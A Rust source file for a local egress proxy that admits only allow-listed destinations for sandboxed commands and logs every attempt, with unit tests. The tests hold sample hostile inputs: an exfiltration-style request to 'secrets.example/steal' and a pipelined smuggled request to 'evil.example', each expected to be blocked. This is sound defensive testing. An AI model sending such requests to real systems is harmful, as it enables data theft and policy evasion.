//! A proxy on this machine that every command's traffic is pointed at. It
//! lets a connection through only if the destination is on the
//! organization's list, and reports each destination so it can be audited.
//!
//! Commands are given the proxy through the usual environment variables.
//! Where the operating system can also forbid a command any other route out
//! (see `shell`), the list is enforced; elsewhere a program that ignores the
//! variables is not stopped.

use std::io::{Read, Write};
use std::net::{Shutdown, SocketAddr, TcpListener, TcpStream, ToSocketAddrs};
#[cfg(target_os = "linux")]
use std::os::unix::net::{UnixListener, UnixStream};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::mpsc::{channel, Receiver, Sender};
use std::sync::{Arc, RwLock};
use std::time::Duration;

const MAX_HEAD: usize = 16 * 1024;
const MAX_CONNECTIONS: usize = 128;
const CONNECT_TIMEOUT: Duration = Duration::from_secs(15);

/// Where commands may connect.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Rules {
    /// True when the organization has chosen not to restrict destinations.
    pub open: bool,
    /// Host names, optionally `*.` for any subdomain and `:port` for one port.
    /// Without a port, only the web ports 80 and 443 are meant.
    pub allow: Vec<String>,
    /// A second list the destination must also satisfy (ADR 0090): one MCP
    /// server's own scope narrows, never widens, what commands may reach.
    pub extra: Option<Box<Rules>>,
}

impl Rules {
    /// What applies when the organization has said nothing: the places
    /// packages and source code usually come from, and nowhere else.
    pub fn built_in() -> Self {
        let allow = [
            "registry.npmjs.org",
            "registry.npmmirror.com",
            "*.npmmirror.com",
            "github.com",
            "*.github.com",
            "gitlab.com",
            "*.gitlab.com",
            "*.githubusercontent.com",
            "gitee.com",
            "crates.io",
            "*.crates.io",
            "static.rust-lang.org",
            "pypi.org",
            "files.pythonhosted.org",
            "pypi.tuna.tsinghua.edu.cn",
            "mirrors.aliyun.com",
            "proxy.golang.org",
            "sum.golang.org",
            "goproxy.cn",
        ];
        Self {
            open: false,
            allow: allow.map(str::to_owned).to_vec(),
            extra: None,
        }
    }

    pub fn permits(&self, host: &str, port: u16) -> bool {
        let own = if self.open {
            true
        } else {
            let host = host.trim_end_matches('.').to_ascii_lowercase();
            self.allow.iter().any(|pattern| {
                let (name, wanted) = match pattern.rsplit_once(':') {
                    Some((name, port)) => match port.parse::<u16>() {
                        Ok(port) => (name, Some(port)),
                        Err(_) => (pattern.as_str(), None),
                    },
                    None => (pattern.as_str(), None),
                };
                let port_ok = match wanted {
                    Some(wanted) => wanted == port,
                    None => port == 80 || port == 443,
                };
                let name_ok = match name.strip_prefix("*.") {
                    // A wildcard covers subdomains, not the bare domain.
                    Some(suffix) => {
                        host.len() > suffix.len() + 1
                            && host.ends_with(suffix)
                            && host[..host.len() - suffix.len()].ends_with('.')
                    }
                    None => host == name,
                };
                port_ok && name_ok
            })
        };
        own && self
            .extra
            .as_ref()
            .is_none_or(|extra| extra.permits(host, port))
    }
}

/// Whether `pattern` is something `Rules::allow` can hold.
pub fn valid_pattern(pattern: &str) -> bool {
    let name = match pattern.rsplit_once(':') {
        Some((name, port)) if port.parse::<u16>().is_ok() => name,
        Some(_) => return false,
        None => pattern,
    };
    let name = name.strip_prefix("*.").unwrap_or(name);
    !name.is_empty()
        && name.len() <= 253
        && name.split('.').all(|label| {
            !label.is_empty()
                && label
                    .bytes()
                    .all(|byte| byte.is_ascii_lowercase() || byte.is_ascii_digit() || byte == b'-')
        })
}

/// Either end of a client connection. On Linux the enforced in-namespace
/// bridge reaches the proxy through a pathname Unix socket, while the ordinary
/// loopback listener remains for the advisory path.
enum ClientStream {
    Tcp(TcpStream),
    #[cfg(target_os = "linux")]
    Unix(UnixStream),
}

impl ClientStream {
    fn try_clone(&self) -> std::io::Result<Self> {
        match self {
            Self::Tcp(stream) => stream.try_clone().map(Self::Tcp),
            #[cfg(target_os = "linux")]
            Self::Unix(stream) => stream.try_clone().map(Self::Unix),
        }
    }

    fn set_read_timeout(&self, timeout: Option<Duration>) -> std::io::Result<()> {
        match self {
            Self::Tcp(stream) => stream.set_read_timeout(timeout),
            #[cfg(target_os = "linux")]
            Self::Unix(stream) => stream.set_read_timeout(timeout),
        }
    }

    fn shutdown_write(&self) -> std::io::Result<()> {
        match self {
            Self::Tcp(stream) => stream.shutdown(Shutdown::Write),
            #[cfg(target_os = "linux")]
            Self::Unix(stream) => stream.shutdown(Shutdown::Write),
        }
    }
}

impl Read for ClientStream {
    fn read(&mut self, buffer: &mut [u8]) -> std::io::Result<usize> {
        match self {
            Self::Tcp(stream) => stream.read(buffer),
            #[cfg(target_os = "linux")]
            Self::Unix(stream) => stream.read(buffer),
        }
    }
}

impl Write for ClientStream {
    fn write(&mut self, buffer: &[u8]) -> std::io::Result<usize> {
        match self {
            Self::Tcp(stream) => stream.write(buffer),
            #[cfg(target_os = "linux")]
            Self::Unix(stream) => stream.write(buffer),
        }
    }

    fn flush(&mut self) -> std::io::Result<()> {
        match self {
            Self::Tcp(stream) => stream.flush(),
            #[cfg(target_os = "linux")]
            Self::Unix(stream) => stream.flush(),
        }
    }
}

/// One attempt to connect somewhere, for the audit log.
pub struct Attempt {
    /// `host:port`.
    pub target: String,
    pub allowed: bool,
}

#[derive(Clone)]
pub struct Proxy {
    pub addr: SocketAddr,
    rules: Arc<RwLock<Rules>>,
    attempts: Arc<std::sync::Mutex<Receiver<Attempt>>>,
}

#[cfg(target_os = "linux")]
fn unix_bind_lock() -> &'static std::sync::Mutex<()> {
    static LOCK: std::sync::OnceLock<std::sync::Mutex<()>> = std::sync::OnceLock::new();
    LOCK.get_or_init(|| std::sync::Mutex::new(()))
}

impl Proxy {
    /// Starts listening on this machine only. `upstream` is the address of a
    /// proxy the network itself requires, if there is one.
    pub fn start(rules: Rules, upstream: Option<String>) -> std::io::Result<Self> {
        let listener = TcpListener::bind("127.0.0.1:0")?;
        let addr = listener.local_addr()?;
        let rules = Arc::new(RwLock::new(rules));
        let (report, attempts) = channel();
        let busy = Arc::new(AtomicUsize::new(0));
        let accept = move |stream: ClientStream,
                           rules: Arc<RwLock<Rules>>,
                           report: Sender<Attempt>,
                           upstream: Option<String>,
                           busy: Arc<AtomicUsize>| {
            // Each connection costs a thread; refuse rather than exhaust them.
            if busy.fetch_add(1, Ordering::SeqCst) >= MAX_CONNECTIONS {
                busy.fetch_sub(1, Ordering::SeqCst);
                return;
            }
            std::thread::spawn(move || {
                let _ = serve(stream, &rules, upstream.as_deref(), &report);
                busy.fetch_sub(1, Ordering::SeqCst);
            });
        };
        let accept = Arc::new(accept);
        {
            let shared = Arc::clone(&rules);
            let accept = Arc::clone(&accept);
            let report_tcp = report.clone();
            let upstream_tcp = upstream.clone();
            let busy_tcp = Arc::clone(&busy);
            std::thread::spawn(move || {
                for stream in listener.incoming().flatten() {
                    accept(
                        ClientStream::Tcp(stream),
                        Arc::clone(&shared),
                        report_tcp.clone(),
                        upstream_tcp.clone(),
                        busy_tcp.clone(),
                    );
                }
            });
        }
        #[cfg(target_os = "linux")]
        if let Some(path) = crate::linux::proxy_socket_path() {
            // One socket path serves the whole process, and the sandbox holder connects to
            // it. Tests build several servers in one process, so a second proxy must not
            // unlink and rebind the socket a live one is listening on (that failed with
            // "Address already in use", or silently took the holder's route away). The
            // lock keeps the check and the bind together.
            let _guard = unix_bind_lock().lock().unwrap_or_else(|e| e.into_inner());
            if std::os::unix::net::UnixStream::connect(&path).is_ok() {
                return Ok(Self {
                    addr,
                    rules,
                    attempts: Arc::new(std::sync::Mutex::new(attempts)),
                });
            }
            let _ = std::fs::remove_file(&path);
            let unix = UnixListener::bind(&path)?;
            let shared = Arc::clone(&rules);
            let accept = Arc::clone(&accept);
            std::thread::spawn(move || {
                for stream in unix.incoming().flatten() {
                    accept(
                        ClientStream::Unix(stream),
                        Arc::clone(&shared),
                        report.clone(),
                        upstream.clone(),
                        busy.clone(),
                    );
                }
            });
        }
        Ok(Self {
            addr,
            rules,
            attempts: Arc::new(std::sync::Mutex::new(attempts)),
        })
    }

    pub fn set_rules(&self, rules: Rules) {
        if let Ok(mut current) = self.rules.write() {
            *current = rules;
        }
    }

    /// Every destination tried since the last call, each once.
    pub fn drain(&self) -> Vec<Attempt> {
        let mut seen: Vec<Attempt> = Vec::new();
        let Ok(attempts) = self.attempts.lock() else {
            return seen;
        };
        while let Ok(attempt) = attempts.try_recv() {
            if !seen
                .iter()
                .any(|known| known.target == attempt.target && known.allowed == attempt.allowed)
            {
                seen.push(attempt);
            }
        }
        seen
    }
}

/// The request line and headers, and whatever followed them in the same read.
fn read_head<S: Read>(stream: &mut S) -> std::io::Result<(String, Vec<u8>)> {
    let mut buffer = Vec::new();
    let mut chunk = [0u8; 2048];
    loop {
        if let Some(end) = buffer.windows(4).position(|window| window == b"\r\n\r\n") {
            let rest = buffer.split_off(end + 4);
            return Ok((String::from_utf8_lossy(&buffer).into_owned(), rest));
        }
        if buffer.len() > MAX_HEAD {
            return Err(std::io::Error::other("request head too large"));
        }
        let read = stream.read(&mut chunk)?;
        if read == 0 {
            return Err(std::io::Error::other(
                "connection closed before the request was complete",
            ));
        }
        buffer.extend_from_slice(&chunk[..read]);
    }
}

/// Splits `host:port`, with `[v6]:port` understood, falling back to `default`.
fn split_host(target: &str, default: u16) -> Option<(String, u16)> {
    let (host, port) = match target.rsplit_once(':') {
        Some((host, port)) if !port.contains(']') => (host, port.parse().ok()?),
        _ => (target, default),
    };
    let host = host.trim_start_matches('[').trim_end_matches(']');
    (!host.is_empty()).then(|| (host.to_owned(), port))
}

fn refuse<S: Write>(stream: &mut S, status: &str, reason: &str) -> std::io::Result<()> {
    let body = format!("{reason}\n");
    write!(stream, "HTTP/1.1 {status}\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}", body.len())
}

fn connect(host: &str, port: u16) -> std::io::Result<TcpStream> {
    let mut last = std::io::Error::other("the name did not resolve");
    for addr in (host, port).to_socket_addrs()? {
        match TcpStream::connect_timeout(&addr, CONNECT_TIMEOUT) {
            Ok(stream) => return Ok(stream),
            Err(error) => last = error,
        }
    }
    Err(last)
}

fn serve(
    mut client: ClientStream,
    rules: &RwLock<Rules>,
    upstream: Option<&str>,
    report: &Sender<Attempt>,
) -> std::io::Result<()> {
    client.set_read_timeout(Some(CONNECT_TIMEOUT))?;
    let (head, rest) = read_head(&mut client)?;
    client.set_read_timeout(None)?;
    let request_line = head.lines().next().unwrap_or_default();
    let mut parts = request_line.split(' ');
    let (method, target, version) = (
        parts.next().unwrap_or_default(),
        parts.next().unwrap_or_default(),
        parts.next().unwrap_or("HTTP/1.1"),
    );
    let tunnel = method.eq_ignore_ascii_case("CONNECT");

    // A tunnel names `host:port`; anything else names a whole `http://` address.
    let (host, port, path) = if tunnel {
        let Some((host, port)) = split_host(target, 443) else {
            return refuse(&mut client, "400 Bad Request", "malformed CONNECT target");
        };
        (host, port, String::new())
    } else {
        let Some(address) = target.strip_prefix("http://") else {
            return refuse(
                &mut client,
                "400 Bad Request",
                "this proxy only accepts CONNECT and http:// requests",
            );
        };
        let (authority, path) = match address.find('/') {
            Some(slash) => (&address[..slash], &address[slash..]),
            None => (address, "/"),
        };
        let Some((host, port)) = split_host(authority, 80) else {
            return refuse(&mut client, "400 Bad Request", "malformed address");
        };
        (host, port, path.to_owned())
    };

    let allowed = rules.read().is_ok_and(|rules| rules.permits(&host, port));
    let _ = report.send(Attempt {
        target: format!("{host}:{port}"),
        allowed,
    });
    if !allowed {
        return refuse(
            &mut client,
            "403 Forbidden",
            &format!("blocked by policy: {host}:{port} is not an allowed destination"),
        );
    }

    let mut server = match upstream {
        Some(proxy) => {
            if !tunnel {
                // Passed on unchanged, a later request on the same connection could name any host.
                return refuse(
                    &mut client,
                    "403 Forbidden",
                    "plain http is not available through this network's proxy; use https",
                );
            }
            let mut server = split_host(proxy, 8080)
                .ok_or_else(|| std::io::Error::other("malformed upstream proxy"))
                .and_then(|(host, port)| connect(&host, port))?;
            write!(
                server,
                "CONNECT {host}:{port} HTTP/1.1\r\nHost: {host}:{port}\r\n\r\n"
            )?;
            let (answer, _) = read_head(&mut server)?;
            if answer.split(' ').nth(1) != Some("200") {
                return refuse(
                    &mut client,
                    "502 Bad Gateway",
                    "the network's proxy refused the connection",
                );
            }
            server
        }
        None => match connect(&host, port) {
            Ok(server) => server,
            Err(error) => {
                return refuse(
                    &mut client,
                    "502 Bad Gateway",
                    &format!("could not reach {host}:{port}: {error}"),
                )
            }
        },
    };

    if tunnel {
        client.write_all(b"HTTP/1.1 200 Connection established\r\n\r\n")?;
    } else {
        // The server is addressed directly now, so it gets the path alone.
        // One request per connection: hop-by-hop keep-alive is stripped and the
        // server is asked to close, or a kept-alive channel would carry later
        // requests — to any host, sight unseen — inside the first one's.
        let mut rewritten = String::new();
        for line in head.lines().skip(1) {
            if line.is_empty() {
                continue;
            }
            let lower = line.to_ascii_lowercase();
            if lower.starts_with("connection:")
                || lower.starts_with("proxy-connection:")
                || lower.starts_with("keep-alive:")
            {
                continue;
            }
            rewritten.push_str(line);
            rewritten.push_str("\r\n");
        }
        write!(
            server,
            "{method} {path} {version}\r\n{rewritten}Connection: close\r\n\r\n"
        )?;
    }
    // Bytes already pulled from the client beyond the head are the request's
    // body up to its declared length; anything further is a pipelined second
    // request, which the one-request-per-connection relay never passes on.
    if tunnel {
        server.write_all(&rest)?;
    } else {
        let declared = head
            .lines()
            .find_map(|line| {
                let (name, value) = line.split_once(':')?;
                if name.trim().eq_ignore_ascii_case("content-length") {
                    value.trim().parse::<usize>().ok()
                } else {
                    None
                }
            })
            .unwrap_or(0);
        server.write_all(&rest[..rest.len().min(declared)])?;
    }

    let (mut client_in, mut server_out) = (client.try_clone()?, server.try_clone()?);
    let upload = std::thread::spawn(move || {
        let _ = std::io::copy(&mut client_in, &mut server_out);
        let _ = server_out.shutdown(Shutdown::Write);
    });
    let _ = std::io::copy(&mut server, &mut client);
    let _ = client.shutdown_write();
    let _ = upload.join();
    Ok(())
}

/// Speaks one request to a proxy at `addr` and reads what it answers; test-only.
/// A successful CONNECT keeps the tunnel open, so reading stops at the first
/// lull rather than at an end that never comes.
#[cfg(test)]
pub(crate) fn test_exchange(addr: &str, request: &str) -> String {
    use std::io::{Read, Write};
    use std::net::TcpStream;
    use std::time::Duration;
    let mut stream = TcpStream::connect(addr).unwrap();
    stream
        .set_read_timeout(Some(Duration::from_millis(1500)))
        .unwrap();
    stream.write_all(request.as_bytes()).unwrap();
    let mut answer = Vec::new();
    let mut chunk = [0_u8; 4096];
    loop {
        match stream.read(&mut chunk) {
            Ok(0) | Err(_) => break,
            Ok(n) => answer.extend_from_slice(&chunk[..n]),
        }
    }
    String::from_utf8_lossy(&answer).into_owned()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rules(allow: &[&str]) -> Rules {
        Rules {
            open: false,
            allow: allow.iter().map(|pattern| (*pattern).to_owned()).collect(),
            extra: None,
        }
    }

    #[test]
    fn matches_exact_names_subdomain_wildcards_and_ports() {
        let rules = rules(&["example.com", "*.corp.example", "git.internal:8443"]);
        assert!(rules.permits("example.com", 443));
        assert!(rules.permits("EXAMPLE.com.", 80));
        assert!(!rules.permits("example.com", 22));
        assert!(!rules.permits("evil-example.com", 443));
        assert!(!rules.permits("example.com.evil.net", 443));

        assert!(rules.permits("a.corp.example", 443));
        assert!(rules.permits("a.b.corp.example", 443));
        assert!(!rules.permits("corp.example", 443));
        assert!(!rules.permits("notcorp.example", 443));

        assert!(rules.permits("git.internal", 8443));
        assert!(!rules.permits("git.internal", 443));
        assert!(Rules {
            open: true,
            allow: vec![],
            extra: None,
        }
        .permits("anything.at.all", 12345));
    }

    #[test]
    fn accepts_only_well_formed_patterns() {
        for good in [
            "example.com",
            "*.example.com",
            "host:8443",
            "10.0.0.5",
            "a-b.example",
        ] {
            assert!(valid_pattern(good), "{good}");
        }
        for bad in [
            "",
            "*",
            "*.",
            "Example.com",
            "exa mple.com",
            "host:port",
            "http://example.com",
            "a..b",
        ] {
            assert!(!valid_pattern(bad), "{bad}");
        }
    }

    /// A server on this machine that answers every request with `body`.
    fn origin(body: &'static str) -> u16 {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        std::thread::spawn(move || {
            for mut stream in listener.incoming().flatten() {
                let _ = read_head(&mut stream);
                let _ = write!(
                    stream,
                    "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
            }
        });
        port
    }

    fn ask(proxy: &Proxy, request: &str) -> String {
        let mut stream = TcpStream::connect(proxy.addr).unwrap();
        stream.write_all(request.as_bytes()).unwrap();
        let mut answer = String::new();
        let _ = stream.read_to_string(&mut answer);
        answer
    }

    #[test]
    fn lets_allowed_destinations_through_and_blocks_the_rest_reporting_both() {
        let port = origin("hello from origin");
        let proxy = Proxy::start(rules(&[&format!("127.0.0.1:{port}")]), None).unwrap();

        let plain = ask(
            &proxy,
            &format!("GET http://127.0.0.1:{port}/x HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n"),
        );
        assert!(plain.contains("hello from origin"), "{plain}");

        // A tunnel carries whatever the client sends once it is established.
        let tunnelled = ask(
            &proxy,
            &format!("CONNECT 127.0.0.1:{port} HTTP/1.1\r\n\r\nGET / HTTP/1.1\r\n\r\n"),
        );
        assert!(
            tunnelled.starts_with("HTTP/1.1 200 Connection established"),
            "{tunnelled}"
        );
        assert!(tunnelled.contains("hello from origin"), "{tunnelled}");

        let blocked = ask(&proxy, "CONNECT secrets.example:443 HTTP/1.1\r\n\r\n");
        assert!(blocked.starts_with("HTTP/1.1 403"), "{blocked}");
        assert!(blocked.contains("blocked by policy"), "{blocked}");
        let also = ask(
            &proxy,
            "GET http://secrets.example/steal?data=1 HTTP/1.1\r\n\r\n",
        );
        assert!(also.starts_with("HTTP/1.1 403"), "{also}");

        let attempts = proxy.drain();
        let summary: Vec<(String, bool)> = attempts
            .into_iter()
            .map(|attempt| (attempt.target, attempt.allowed))
            .collect();
        assert!(
            summary.contains(&(format!("127.0.0.1:{port}"), true)),
            "{summary:?}"
        );
        assert!(
            summary.contains(&("secrets.example:443".to_owned(), false)),
            "{summary:?}"
        );
        assert!(
            summary.contains(&("secrets.example:80".to_owned(), false)),
            "{summary:?}"
        );
        assert!(proxy.drain().is_empty());
    }

    #[test]
    fn plain_http_is_one_request_per_connection_with_close_forwarded() {
        // The origin records exactly what it is asked, connection and all.
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        let (tx, rx) = std::sync::mpsc::channel::<String>();
        std::thread::spawn(move || {
            for mut stream in listener.incoming().flatten() {
                let (head, rest) = match read_head(&mut stream) {
                    Ok(seen) => seen,
                    Err(_) => continue,
                };
                // Everything that arrives in the first moments after the head:
                // the body belongs there, a pipelined second request must not.
                let mut beyond = rest;
                stream
                    .set_read_timeout(Some(Duration::from_millis(300)))
                    .unwrap();
                let mut buf = [0u8; 4096];
                while let Ok(n) = stream.read(&mut buf) {
                    if n == 0 {
                        break;
                    }
                    beyond.extend_from_slice(&buf[..n]);
                }
                let _ = tx.send(format!(
                    "{head}|{}",
                    String::from_utf8_lossy(&beyond).into_owned()
                ));
                let _ = write!(stream, "HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n");
            }
        });
        let proxy = Proxy::start(rules(&[&format!("127.0.0.1:{port}")]), None).unwrap();

        // A client asking for keep-alive — as browsers do by default — still
        // has the server asked to close, and its own hop-by-hop lines stripped.
        ask(
            &proxy,
            &format!(
                "GET http://127.0.0.1:{port}/x HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: keep-alive\r\nKeep-Alive: timeout=5\r\n\r\n"
            ),
        );
        let seen = rx.recv_timeout(Duration::from_secs(5)).unwrap();
        assert!(seen.contains("Connection: close"), "{seen}");
        assert!(!seen.contains("keep-alive"), "{seen}");
        assert!(!seen.contains("Keep-Alive"), "{seen}");

        // A pipelined second request read along with the first never reaches
        // the origin past the declared body length.
        ask(
            &proxy,
            &format!(
                "POST http://127.0.0.1:{port}/x HTTP/1.1\r\nContent-Length: 4\r\n\r\nbodyGET http://evil.example/ HTTP/1.1\r\n\r\n"
            ),
        );
        let seen = rx.recv_timeout(Duration::from_secs(5)).unwrap();
        let rest = seen.rsplit('|').next().unwrap_or_default();
        assert_eq!(rest, "body", "{seen}");
        assert!(!seen.contains("evil.example"), "{seen}");
    }

    #[test]
    fn follows_a_change_of_rules_without_restarting() {
        let port = origin("ok");
        let proxy = Proxy::start(rules(&[]), None).unwrap();
        let request = format!("GET http://127.0.0.1:{port}/ HTTP/1.1\r\n\r\n");
        assert!(ask(&proxy, &request).starts_with("HTTP/1.1 403"));
        proxy.set_rules(Rules {
            open: true,
            allow: vec![],
            extra: None,
        });
        assert!(ask(&proxy, &request).contains("ok"));
    }
}
